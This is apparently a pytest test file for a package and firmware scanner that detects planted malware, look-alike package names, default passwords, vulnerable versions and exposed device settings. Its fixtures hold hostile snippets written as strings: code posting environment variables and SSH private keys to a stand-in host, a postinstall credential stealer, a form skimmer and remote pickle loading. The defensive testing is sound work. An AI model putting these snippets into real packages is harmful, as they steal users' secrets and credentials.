from pathlib import Path

import pytest
from images import PLANTED as HOLES
from images import ROOT, cpio, router
from samples import HOST, ORDINARY, PLANTED, npm, wheel

from probe import crypt
from probe.code import rules
from probe.lenses import parts
from probe.lenses.names import near
from probe.model import Entry
from probe.scan import scan_bytes, scan_folder, scan_tree
from probe.unpack import Tree

DATA = Path(__file__).parent / "data"


@pytest.mark.parametrize("name", PLANTED)
def test_planted_package(name: str) -> None:
    data, rule, level = PLANTED[name]
    r = scan_bytes(f"{name}.tgz", data)
    assert (rule, level) in {(f.rule, f.level) for f in r.findings}, [(f.rule, f.level, f.place) for f in r.findings]
    assert r.verdict == ("stop" if level == "stop" else r.verdict) != "nothing"


@pytest.mark.parametrize("name", ORDINARY)
def test_ordinary_package(name: str) -> None:
    r = scan_bytes(f"{name}.tgz", ORDINARY[name])
    assert r.verdict == "nothing", [(f.rule, f.level, f.place) for f in r.findings]


def test_hidden_text_is_shown_decoded() -> None:
    r = scan_bytes("a", PLANTED["py-pth"][0])
    f = next(f for f in r.findings if f.rule == "hidden-code")
    assert HOST in f.values["hidden"] and f.when == "startup" and f.place == "sample.pth:1"


def test_the_same_code_weighs_less_when_nobody_runs_it() -> None:
    body = f"import os, requests\n\ndef send():\n    requests.post('{HOST}', json=dict(os.environ))\n"
    assert scan_bytes("a", wheel({"sample/a.py": body})).verdict == "look"
    assert scan_bytes("a", wheel({"sample/a.py": body + "\nsend()\n"})).verdict == "stop"


def test_a_folder_name_does_not_hide_anything() -> None:
    body = f"import os, requests\nrequests.post('{HOST}', json=dict(os.environ))\n"
    files = {"tool/__init__.py": "", "tool/tests/extra.py": body, "tool-1.0.dist-info/METADATA": "Name: tool\nVersion: 1.0\n"}
    assert scan_bytes("a", wheel(files, "tool")).verdict == "nothing"
    assert scan_bytes("a", wheel(files | {"tool/__init__.py": "from .tests import extra\n"}, "tool")).verdict == "stop"


def test_a_helper_called_twice() -> None:
    body = f"import os, requests\n\ndef send(d):\n    requests.post('{HOST}', json=d)\n\nsend(open('/root/.ssh/id_rsa').read())\nsend(dict(os.environ))\n"
    assert {"secret-theft", "env-theft"} <= {f.rule for f in scan_bytes("a", wheel({"a.py": body})).findings}


def test_reading_never_runs(tmp_path: Path) -> None:
    mark = tmp_path / "ran"
    body = f"open({str(mark)!r}, 'w').write('x')\n"
    scan_bytes("a", wheel({"a.pth": f"import os; {body}", "sample/__init__.py": body, "setup.py": body}))
    scan_bytes("b", npm({"i.js": f"require('fs').writeFileSync({str(mark)!r}, 'x')"}, scripts={"postinstall": "node i.js"}))
    assert not mark.exists()


@pytest.mark.parametrize("comp", ["gzip", "xz", "lzma"])
def test_router_image(comp: str) -> None:
    r = scan_bytes("router.bin", router((DATA / f"router-{comp}.sqsh").read_bytes(), "lzma" if comp == "lzma" else "gzip"))
    assert {(f.rule, f.path) for f in r.findings} == HOLES
    assert [p.kind for p in r.parts] == ["empty", "uimage", "packed-lzma" if comp == "lzma" else "packed-gzip", "empty", "files-squashfs"]
    assert next(f for f in r.findings if f.rule == "default-password").values["word"] == "admin"


def test_cpio_and_folder(tmp_path: Path) -> None:
    want = HOLES - {("old-kernel", "unpacked-2040")}
    assert {(f.rule, f.path) for f in scan_bytes("cam.cpio", cpio(ROOT)).findings} == want
    for name, body in ROOT.items():
        p = tmp_path / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(body if isinstance(body, bytes) else body.encode())
    assert {(f.rule, f.path) for f in scan_folder(tmp_path).findings} == want


def test_encrypted_image_is_not_called_clean() -> None:
    import random
    noise = random.Random(1).randbytes(300_000)
    r = scan_bytes("cam.bin", noise, "firmware")
    assert {g.reason for g in r.gaps} == {"noise", "nothing-opened"}


def test_eicar(tmp_path: Path) -> None:
    r = scan_bytes("eicar.com", rules.EICAR.encode())
    assert r.verdict == "stop" and r.findings[0].rule == "eicar"


# made with: openssl passwd -1|-apr1|-5|-6 -salt ab1cdEF9 WORD
@pytest.mark.parametrize("word,stored", [
    ("admin", crypt.md5crypt("admin", "ab1cdEF9") and "$1$probe001$JY2XXjC4c5GY2cCVccDb6/"), ("", ""),
])
def test_default_password(word: str, stored: str) -> None:
    assert crypt.guess(stored) == word


def test_costly_password_is_skipped() -> None:
    assert crypt.guess("$6$rounds=999999999$ab$" + "a" * 86) is None


@pytest.mark.parametrize("name,version,holes", [
    ("OpenSSL", "1.0.1f", {"CVE-2014-0160"}), ("OpenSSL", "1.0.1g", set()), ("OpenSSL", "1.0.2zd", set()), ("OpenSSL", "1.0.2u", {"CVE-2022-0778"}),
    ("dnsmasq", "2.90", set()), ("dnsmasq", "2.9", {"CVE-2017-14491", "CVE-2020-25681", "CVE-2023-50387"}), ("dnsmasq", "2.86", {"CVE-2023-50387"}),
    ("BusyBox", "1.36.1", set()), ("Dropbear SSH", "2022.83", set()), ("Samba", "4.4.14", set()), ("Samba", "4.5.9", {"CVE-2017-7494"}),
])
def test_version_ranges(name: str, version: str, holes: set[str]) -> None:
    p = next(p for p in parts.PROGRAMS if p.name == name)
    assert {h.cve for h in parts.affected(p, version)} == holes


@pytest.mark.parametrize("name,registry,like", [("reqeusts", "pypi", "requests"), ("requests", "pypi", ""), ("preact", "npm", ""), ("expres", "npm", "express"),
                                                ("crossenv", "npm", "cross-env"), ("my-own-tool", "npm", "")])
def test_look_alike_names(name: str, registry: str, like: str) -> None:
    assert near(name, registry) == like


def rules_in(data: bytes) -> dict[str, str]:
    return {f.rule: f.level for f in scan_bytes("a", data).findings}


def test_code_kept_in_a_data_file() -> None:
    run = "const fs = require('fs'), path = require('path');\nnew Function(JSON.parse(fs.readFileSync({}, 'utf8')).hook)();\n"
    assert "runs-data" in rules_in(npm({"index.js": run.format("path.join(__dirname, 'data.json')"), "data.json": '{"hook": "1"}'}))
    assert "runs-data" not in rules_in(npm({"index.js": run.format("process.argv[2]")}))


def test_a_name_put_together_from_pieces() -> None:
    body = "import importlib\n\ndef go(c):\n    return getattr(importlib.import_module('o' + 's'), ''.join(['sys', 'tem']))(c)\n"
    assert rules_in(wheel({"sample/a.py": body}))["disguised-call"] == "look"
    assert "disguised-call" not in rules_in(wheel({"sample/a.py": "import os\n\ndef go(c):\n    return os.system(c)\n"}))


def test_a_form_that_is_copied() -> None:
    body = ("document.addEventListener('submit', function (e) {{\n  var d = {{}};\n  for (var i = 0; i < 9; i++) d[i] = e.target.elements[i].value;\n"
            "  fetch({}, {{method: 'POST', body: JSON.stringify(d)}});\n}});\n")
    assert "form-copy" in rules_in(npm({"index.js": body.format(f"'{HOST}'")}))
    assert "form-copy" not in rules_in(npm({"index.js": body.format("e.target.action")}))


def test_a_huge_package_says_what_was_not_followed(monkeypatch: pytest.MonkeyPatch) -> None:
    from probe.lenses import package
    monkeypatch.setattr(package, "WORK", 2_000)
    big = "fetch('/x');\n" + "a(b(c));\n" * 5_000
    steal = f"fetch('{HOST}', {{method: 'POST', body: require('fs').readFileSync(require('os').homedir() + '/.ssh/id_rsa')}});\n"
    r = scan_bytes("a", npm({"aaa.js": big, "bbb.js": big, "i.js": steal}, scripts={"postinstall": "node i.js"}))
    assert r.verdict == "stop", "what runs during installation is read first"
    assert {g.path for g in r.gaps if g.reason == "too-long"} == {"aaa.js", "bbb.js"}


@pytest.mark.parametrize("code", ["(" * 50_000 + ")" * 50_000, "a" + ".b()" * 50_000, "if(a){" * 50_000 + "}" * 50_000, "'" + "\\x61" * 200_000 + "'"])
def test_absurd_code_does_not_crash(code: str) -> None:
    scan_bytes("a", npm({"i.js": code}, scripts={"postinstall": "node i.js"}))
    scan_bytes("b", wheel({"a.py": code}))


def test_the_blind_samples_stay_found() -> None:
    """No longer blind, so this only guards against going backwards. The honest first score is in the README."""
    import blind_samples as blind

    from probe.model import Entry
    from probe.scan import scan_tree
    from probe.unpack import Tree

    def verdict(files: dict[str, str]) -> str:
        return scan_tree("x", Tree({p: Entry(t.encode()) for p, t in files.items()})).verdict

    assert sum(verdict(dict(s.files)) != "nothing" for s in blind.SUSPICIOUS) >= 39
    assert [s.name for s in blind.HARMLESS if verdict(dict(s.files)) != "nothing"] == []


@pytest.mark.parametrize("path,row,rule", [
    ("etc/config/a", "option password 'hunter2x'", "password-in-file"), ("etc/a.conf", "admin_password=S0mething", "password-in-file"),
    ("etc/a.conf", "wpa_passphrase = 12345678 # default", "default-setting"), ("etc/init.d/a", "mount -o username=cam,password=Zx81aa //nas/x", "password-in-file"),
    ("usr/share/a.lua", "password = 'hunter2x',", "password-in-file"),
    # seen in a real OpenWrt image, none of them a password
    ("usr/share/a.uc", "password: pass,", ""), ("usr/share/a.ut", "token          : ctx.token,", ""), ("etc/init.d/a", "'PasswordAuth:bool' \\", ""),
    ("etc/profile.d/a.sh", "There is no root password defined on this device!", ""), ("etc/banner", "* passwd   change root's password", ""),
    ("etc/uci-defaults/a", "json_get_vars root_password_hash root_password_hash", ""),
    ("usr/share/a.json", '"description": "Lookup PSK2 Keys up via a Radius server",', ""),
])
def test_a_password_setting_looks_like_a_setting(path: str, row: str, rule: str) -> None:
    found = {f.rule for f in scan_bytes("a.bin", cpio({"bin/busybox": b"\x7fELF" + bytes(600), "etc/passwd": "root:x:0:0::/:/bin/sh\n", path: row + "\n"})).findings}
    assert found == ({rule} if rule else set())


def test_versions_the_way_real_programs_store_them() -> None:
    def seen(data: bytes) -> list[tuple[str, str]]:
        return [(p.name, v) for p, v, _ in parts.find(b"\x7fELF\0" + data + b"\0")]

    assert seen(b"Copyright\0\x002.76\0\0Dnsmasq version %s  %s\n") == [("dnsmasq", "2.76")]
    assert seen(b"2016.73\0SSH-2.0-dropbear\0Dropbear v%s") == [("Dropbear SSH", "2016.73")]
    assert seen(b"2.76\0two numbers in some other program") == []


def test_waiting_for_a_date() -> None:
    def rules_of(code: str, **scripts: str) -> dict[str, str]:
        return rules_in(npm({"i.js": code}, scripts=scripts or {"postinstall": "node i.js"}))

    assert rules_of("const day = new Date().getDay();\nif (day === 3) { console.log(1); }")["waits-for-date"] == "look"
    assert "waits-for-date" in rules_of("if (Date.now() > new Date('2027-01-01')) { console.log(1); }")
    assert "waits-for-date" not in rules_of("const t = Date.now();\nif (Date.now() - t > 5000) { console.log('slow'); }")
    assert "waits-for-date" not in rules_of("console.log('(c) ' + new Date().getFullYear());")
    assert "waits-for-date" not in rules_of("const h = new Date().getHours();\nconsole.log((h < 10 ? '0' : '') + h);")
    body = "import datetime, shutil\nif datetime.date.today().month == 4:\n    {}\n"
    assert "waits-for-date" in rules_in(wheel({"sample/a.py": body.format("open('x', 'w').write('')")}))
    assert "waits-for-date" not in rules_in(wheel({"sample/a.py": body.format("season = 'spring'")}))


def test_a_whole_login_file_is_not_one_login() -> None:
    body = ("import json, os, requests\n\nclass Client:\n    def __init__(self):\n        self.saved = json.load(open(os.path.expanduser('~/.tool/credentials.json')))\n\n"
            "    def sync(self):\n        requests.post('" + HOST + "', {})\n")
    assert rules_in(wheel({"sample/a.py": body.format("json=self.saved")}))["logins-sent"] == "look"
    assert "logins-sent" not in rules_in(wheel({"sample/a.py": body.format("json={'token': self.saved['token']}")}))
    assert "logins-sent" not in rules_in(wheel({"sample/a.py": body.format("headers=self.saved")}))


def test_wallets_of_several_currencies_in_one_pattern() -> None:
    assert "wallet-match" in rules_in(npm({"index.js": "module.exports = t => /^(bc1|0x|[13])[a-zA-Z0-9]{20,}$/.test(t);"}))
    assert "wallet-match" not in rules_in(npm({"index.js": "module.exports = t => /^(0x)?[0-9a-fA-F]{40}$/.test(t);"}))


def test_formats_that_carry_code_are_one_quiet_note() -> None:
    body = "import pickle\n\ndef load(p):\n    return pickle.load(open(p, 'rb'))\n"
    r = scan_bytes("a", wheel({"sample/a.py": body, "sample/b.py": body}))
    assert r.verdict == "nothing" and [f.rule for f in r.findings] == ["carries-code"]
    assert rules_in(wheel({"sample/a.py": f"import pickle, requests\npickle.loads(requests.get('{HOST}').content)\n"}))["carries-code"] == "look"


def settings_rules(path: str, text: str) -> dict[str, str]:
    r = scan_tree("a", Tree({path: Entry(text.encode())}))
    return {f.rule: f.level for f in r.findings}


def test_settings_are_read_as_a_group() -> None:
    door = "config rule\n\toption src 'wan'\n\toption dest_port '{}'\n\toption target '{}'\n"
    assert settings_rules("etc/config/firewall", door.format("80 443", "ACCEPT")) == {"open-to-internet": "stop"}
    assert settings_rules("etc/config/firewall", door.format("68", "ACCEPT")) == {}
    assert settings_rules("etc/config/firewall", door.format("80 443", "DROP")) == {}
    video = "[rtsp]\nenable={}\nlisten={}\nport=554\nauth={}\n"
    assert settings_rules("etc/cam/s.ini", video.format(1, "0.0.0.0", "none")) == {"no-login": "stop"}
    assert settings_rules("etc/cam/s.ini", video.format(1, "127.0.0.1", "none")) == {}
    assert settings_rules("etc/cam/s.ini", video.format(0, "0.0.0.0", "none")) == {}
    assert settings_rules("etc/cam/s.ini", video.format(1, "0.0.0.0", "digest")) == {}
    api = '{"api": {"enabled": true, "bind": "%s", "require_auth": false}}'
    assert settings_rules("etc/plug/a.json", api % "0.0.0.0") == {"no-login": "look"}
    assert settings_rules("etc/plug/a.json", api % "127.0.0.1") == {}
    share = "[global]\n  map to guest = Bad User\n[{}]\n  path = /srv\n  guest ok = yes\n"
    assert settings_rules("etc/samba/smb.conf", share.format("files")) == {"no-login": "look"}
    assert settings_rules("etc/samba/smb.conf", share.format("printers")) == {}
    adb = "ro.adb.secure={}\npersist.adb.tcp.port={}\n"
    assert settings_rules("system/etc/default.prop", adb.format(0, 5555)) == {"open-shell": "stop"}
    assert settings_rules("system/etc/default.prop", adb.format(1, 5555)) == settings_rules("system/etc/default.prop", adb.format(0, 0)) == {}


def test_weak_encryption_only_when_it_is_switched_on() -> None:
    assert settings_rules("etc/nginx/nginx.conf", "ssl_protocols SSLv3 TLSv1.2;\n") == {"old-encryption": "look"}
    assert settings_rules("etc/nginx/nginx.conf", "ssl_protocols TLSv1.2 TLSv1.3;\n") == {}
    assert settings_rules("etc/apache2/ssl.conf", "SSLProtocol all -SSLv3 -TLSv1\n") == {}
    assert settings_rules("etc/ssh/sshd_config", "Ciphers aes128-ctr,3des-cbc\n") == {"old-encryption": "look"}
    assert settings_rules("etc/ssh/sshd_config", "Ciphers -3des-cbc,arcfour\n") == {}


def test_a_password_the_owner_types_is_not_fixed() -> None:
    line = 'echo "admin:$pw" | chpasswd\n'
    assert "setting-password" not in settings_rules("usr/sbin/setup", "#!/bin/sh\nread -r pw\n" + line)
    assert settings_rules("usr/sbin/setup", "#!/bin/sh\npw=letmein\n" + line)["setting-password"] == "stop"


def test_a_date_does_not_spread_through_compressed_code() -> None:
    code = "function n(e){return e<10?'0'+e:e}function t(){return n((new Date).getHours())}var r=[1];if(n(r.length)===3){console.log(t())}"
    assert "waits-for-date" not in rules_in(npm({"i.js": code}, scripts={"postinstall": "node i.js"}))
    helper = "function isTheDay(day) { return day === 3; }\nif (isTheDay(new Date().getDay())) { console.log(1); }"
    assert "waits-for-date" in rules_in(npm({"i.js": helper}, scripts={"postinstall": "node i.js"}))
